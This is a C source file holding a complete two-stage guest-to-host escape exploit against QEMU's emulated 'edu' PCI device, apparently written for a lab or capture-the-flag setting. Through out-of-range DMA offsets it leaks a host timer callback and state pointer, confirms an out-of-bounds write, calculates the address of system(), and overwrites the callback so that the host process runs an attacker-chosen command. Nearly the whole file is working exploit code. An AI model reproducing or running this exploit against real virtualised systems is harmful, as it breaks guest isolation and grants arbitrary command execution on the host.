#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <unistd.h>

#define EDU_VENDOR_ID 0x1234
#define EDU_DEVICE_ID 0x11e8
#define EDU_BAR_SIZE (1u << 20)

#define EDU_REG_ID 0x00
#define EDU_REG_FACTOR 0x08
#define EDU_REG_STATUS 0x20
#define EDU_REG_DMA_SRC 0x80
#define EDU_REG_DMA_DST 0x88
#define EDU_REG_DMA_CNT 0x90
#define EDU_REG_DMA_CMD 0x98

#define EDU_DMA_RUN 0x1
#define EDU_DMA_TO_PCI 0x2
#define EDU_DMA_FROM_PCI 0x0

#define EDU_DMA_START 0x40000u

#ifndef EDU_DMA_TIMER_OFF
#define EDU_DMA_TIMER_OFF 0
#endif
#ifndef SYSTEM_PLT_OFF
#define SYSTEM_PLT_OFF 0
#endif
#ifndef EDUSTATE_DMABUF_OFF
#define EDUSTATE_DMABUF_OFF 0
#endif
#ifndef EDUSTATE_DMADST_OFF
#define EDUSTATE_DMADST_OFF 0
#endif

#define CANARY_MAGIC 0x4733366D61696431ULL
#define LOW_PHYS_LIMIT ((uint64_t)1 << 28)
#define POOL_PAGES 32768

__attribute__((noreturn)) static void die(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fprintf(stderr, "FATAL: ");
    vfprintf(stderr, fmt, ap);
    fprintf(stderr, "\n");
    va_end(ap);
    exit(1);
}

static inline void mmio_w32(volatile void *bar, uint32_t off, uint32_t v)
{
    *(volatile uint32_t *)((char *)bar + off) = v;
}

static inline uint32_t mmio_r32(volatile void *bar, uint32_t off)
{
    return *(volatile uint32_t *)((char *)bar + off);
}

static inline uint64_t mmio_r64(volatile void *bar, uint32_t off)
{
    return *(volatile uint64_t *)((char *)bar + off);
}

static inline void mmio_w64(volatile void *bar, uint32_t off, uint64_t v)
{
    mmio_w32(bar, off, (uint32_t)v);
    mmio_w32(bar, off + 4, (uint32_t)(v >> 32));
}

static int find_edu(char *bdf_out, size_t n)
{
    DIR *d = opendir("/sys/bus/pci/devices");
    struct dirent *e;
    if (!d)
        die("opendir /sys/bus/pci/devices: %s", strerror(errno));
    while ((e = readdir(d))) {
        char path[512];
        unsigned int v, dv;
        FILE *f;
        if (e->d_name[0] == '.')
            continue;
        snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/vendor", e->d_name);
        f = fopen(path, "r");
        if (!f)
            continue;
        if (fscanf(f, "0x%x", &v) != 1) {
            fclose(f);
            continue;
        }
        fclose(f);
        snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/device", e->d_name);
        f = fopen(path, "r");
        if (!f)
            continue;
        if (fscanf(f, "0x%x", &dv) != 1) {
            fclose(f);
            continue;
        }
        fclose(f);
        if (v == EDU_VENDOR_ID && dv == EDU_DEVICE_ID) {
            snprintf(bdf_out, n, "%s", e->d_name);
            closedir(d);
            return 0;
        }
    }
    closedir(d);
    return -1;
}

static volatile void *map_bar0(const char *bdf)
{
    char path[512];
    int fd;
    void *bar;
    snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/resource0", bdf);
    fd = open(path, O_RDWR | O_SYNC);
    if (fd < 0)
        die("open %s: %s", path, strerror(errno));
    bar = mmap(NULL, EDU_BAR_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (bar == MAP_FAILED)
        die("mmap BAR0: %s", strerror(errno));
    close(fd);
    return bar;
}

static void pci_enable_bus_master(const char *bdf)
{
    char path[512];
    int fd;
    uint16_t cmd = 0;
    snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/config", bdf);
    fd = open(path, O_RDWR);
    if (fd < 0)
        die("open %s: %s", path, strerror(errno));
    if (pread(fd, &cmd, sizeof cmd, 0x04) != sizeof cmd)
        die("pread COMMAND: %s", strerror(errno));
    if (!(cmd & 0x4)) {
        cmd |= 0x4;
        if (pwrite(fd, &cmd, sizeof cmd, 0x04) != sizeof cmd)
            die("pwrite COMMAND: %s", strerror(errno));
    }
    close(fd);
}

static uint64_t virt_to_phys(const void *vaddr)
{
    static int pm_fd = -1;
    uint64_t entry;
    uint64_t v = (uint64_t)vaddr;
    uint64_t ps = sysconf(_SC_PAGESIZE);
    if (pm_fd < 0) {
        pm_fd = open("/proc/self/pagemap", O_RDONLY);
        if (pm_fd < 0)
            die("open /proc/self/pagemap: %s", strerror(errno));
    }
    if (pread(pm_fd, &entry, sizeof entry, (v / ps) * sizeof entry) != sizeof entry)
        die("pread pagemap: %s", strerror(errno));
    if (!(entry & (1ULL << 63)))
        die("page %p not present", vaddr);
    if ((entry & ((1ULL << 55) - 1)) == 0)
        die("PFN zero for %p", vaddr);
    return (entry & ((1ULL << 55) - 1)) * ps + (v % ps);
}

struct pagebuf {
    void *virt;
    uint64_t phys;
    size_t size;
};

static struct pagebuf pool;
static size_t pool_next;

static void pool_init(void)
{
    struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
    setrlimit(RLIMIT_MEMLOCK, &rl);
    size_t len = (size_t)POOL_PAGES * sysconf(_SC_PAGESIZE);
    pool.virt = mmap(NULL, len, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
    if (pool.virt == MAP_FAILED)
        die("pool mmap: %s", strerror(errno));
    if (mlock(pool.virt, len) < 0)
        die("pool mlock: %s", strerror(errno));
    pool.size = len;
}

static struct pagebuf dma_alloc_low(void)
{
    size_t ps = sysconf(_SC_PAGESIZE);
    for (; pool_next < POOL_PAGES; pool_next++) {
        void *v = (char *)pool.virt + pool_next * ps;
        uint64_t phys = virt_to_phys(v);
        if (phys < LOW_PHYS_LIMIT) {
            struct pagebuf b = { v, phys, ps };
            pool_next++;
            return b;
        }
    }
    die("pool exhausted: no page below 256 MiB");
}

static void dma_run(volatile void *bar, uint64_t guest_phys,
                    uint64_t buf_off, uint64_t count, uint32_t direction)
{
    if (direction == EDU_DMA_FROM_PCI) {
        mmio_w64(bar, EDU_REG_DMA_SRC, guest_phys);
        mmio_w64(bar, EDU_REG_DMA_DST, buf_off);
    } else {
        mmio_w64(bar, EDU_REG_DMA_SRC, buf_off);
        mmio_w64(bar, EDU_REG_DMA_DST, guest_phys);
    }
    mmio_w64(bar, EDU_REG_DMA_CNT, count);
    mmio_w64(bar, EDU_REG_DMA_CMD, EDU_DMA_RUN | direction);
    for (int i = 0; i < 200; i++) {
        if (!(mmio_r32(bar, EDU_REG_DMA_CMD) & EDU_DMA_RUN))
            return;
        usleep(10000);
    }
    die("DMA never completed");
}

static void dma_trigger_nowait(volatile void *bar, uint32_t direction)
{
    mmio_w64(bar, EDU_REG_DMA_CMD, EDU_DMA_RUN | direction);
}

static void sanity_factorial(volatile void *bar)
{
    mmio_w32(bar, EDU_REG_FACTOR, 5);
    for (int i = 0; i < 1000 && (mmio_r32(bar, EDU_REG_STATUS) & 0x1); i++)
        usleep(1000);
    uint32_t r = mmio_r32(bar, EDU_REG_FACTOR);
    if (r != 120)
        die("factorial sanity failed: %u", r);
    printf("[+] factorial sanity: 5! = 120\n");
}

static void sanity_roundtrip(volatile void *bar)
{
    struct pagebuf src = dma_alloc_low();
    struct pagebuf dst = dma_alloc_low();
    const char *msg = "edu dma roundtrip works";
    strcpy(src.virt, msg);
    dma_run(bar, src.phys, EDU_DMA_START, 64, EDU_DMA_FROM_PCI);
    dma_run(bar, dst.phys, EDU_DMA_START, 64, EDU_DMA_TO_PCI);
    if (memcmp(src.virt, dst.virt, strlen(msg)) != 0)
        die("DMA roundtrip mismatch");
    printf("[+] DMA roundtrip ok\n");
}

static struct pagebuf leak_timer(volatile void *bar)
{
    struct pagebuf leak = dma_alloc_low();
    memset(leak.virt, 0xa5, leak.size);
    dma_run(bar, leak.phys, EDU_DMA_START - 0x20, 0x10, EDU_DMA_TO_PCI);
    return leak;
}

static void do_stage1(volatile void *bar)
{
    struct pagebuf leak = leak_timer(bar);
    uint64_t cb = ((uint64_t *)leak.virt)[0];
    uint64_t opaque = ((uint64_t *)leak.virt)[1];
    if (cb == 0 || (cb >> 47) != 0)
        die("oob read leak failed: cb=0x%016llx opaque=0x%016llx",
            (unsigned long long)cb, (unsigned long long)opaque);
    printf("STAGE1-OOB-READ cb=0x%016llx opaque=0x%016llx\n",
           (unsigned long long)cb, (unsigned long long)opaque);

    uint64_t canary_off = EDU_DMA_START - (EDUSTATE_DMABUF_OFF - EDUSTATE_DMADST_OFF);
    struct pagebuf pg = dma_alloc_low();
    *(uint64_t *)pg.virt = CANARY_MAGIC;
    dma_run(bar, pg.phys, canary_off, 8, EDU_DMA_FROM_PCI);
    uint64_t reg = mmio_r64(bar, EDU_REG_DMA_DST);
    printf("STAGE1-OOB-WRITE reg=0x%016llx expected=0x%016llx\n",
           (unsigned long long)reg, (unsigned long long)CANARY_MAGIC);
    if (reg != CANARY_MAGIC)
        die("oob write canary mismatch");
    mmio_w64(bar, EDU_REG_DMA_DST, EDU_DMA_START);
    printf("STAGE1-OK\n");
}

static void do_stage2(volatile void *bar, const char *cmd)
{
    struct pagebuf leak = leak_timer(bar);
    uint64_t cb = ((uint64_t *)leak.virt)[0];
    uint64_t opaque = ((uint64_t *)leak.virt)[1];
    if (cb == 0 || (cb >> 47) != 0)
        die("leak failed: cb=0x%016llx opaque=0x%016llx",
            (unsigned long long)cb, (unsigned long long)opaque);
    if ((cb & 0xfff) != (EDU_DMA_TIMER_OFF & 0xfff))
        die("leak sanity failed: cb=0x%016llx", (unsigned long long)cb);

    uint64_t pie_base = cb - EDU_DMA_TIMER_OFF;
    uint64_t system_addr = pie_base + SYSTEM_PLT_OFF;
    uint64_t cmd_host_addr = opaque + EDUSTATE_DMABUF_OFF;
    printf("STAGE2-LEAK cb=0x%016llx opaque=0x%016llx pie=0x%016llx system=0x%016llx dmabuf=0x%016llx\n",
           (unsigned long long)cb, (unsigned long long)opaque,
           (unsigned long long)pie_base, (unsigned long long)system_addr,
           (unsigned long long)cmd_host_addr);

    struct pagebuf cmdpg = dma_alloc_low();
    memset(cmdpg.virt, 0, cmdpg.size);
    strcpy(cmdpg.virt, cmd);
    dma_run(bar, cmdpg.phys, EDU_DMA_START, strlen(cmd) + 1, EDU_DMA_FROM_PCI);

    struct pagebuf payload = dma_alloc_low();
    uint64_t *p = (uint64_t *)payload.virt;
    p[0] = system_addr;
    p[1] = cmd_host_addr;
    dma_run(bar, payload.phys, EDU_DMA_START - 0x20, 16, EDU_DMA_FROM_PCI);

    printf("STAGE2-TRIGGERED cmd=%s\n", cmd);
    fflush(stdout);
    dma_trigger_nowait(bar, EDU_DMA_FROM_PCI);
}

int main(int argc, char **argv)
{
    if (geteuid() != 0)
        die("run as root");
    pool_init();
    if (argc < 2 || (strcmp(argv[1], "stage1") && strcmp(argv[1], "stage2")))
        die("usage: %s stage1|stage2 [cmd]", argv[0]);
    if (EDU_DMA_TIMER_OFF == 0 || EDUSTATE_DMABUF_OFF == 0)
        die("build offsets not injected");

    char bdf[256];
    if (find_edu(bdf, sizeof bdf) < 0)
        die("EDU device not found");
    printf("[+] EDU at %s\n", bdf);
    pci_enable_bus_master(bdf);
    volatile void *bar = map_bar0(bdf);
    printf("[+] BAR0 mapped, ID = 0x%08x\n", mmio_r32(bar, EDU_REG_ID));
    sanity_factorial(bar);
    sanity_roundtrip(bar);
    if (!strcmp(argv[1], "stage1"))
        do_stage1(bar);
    else
        do_stage2(bar, argc > 2 ? argv[2] : "true");
    return 0;
}
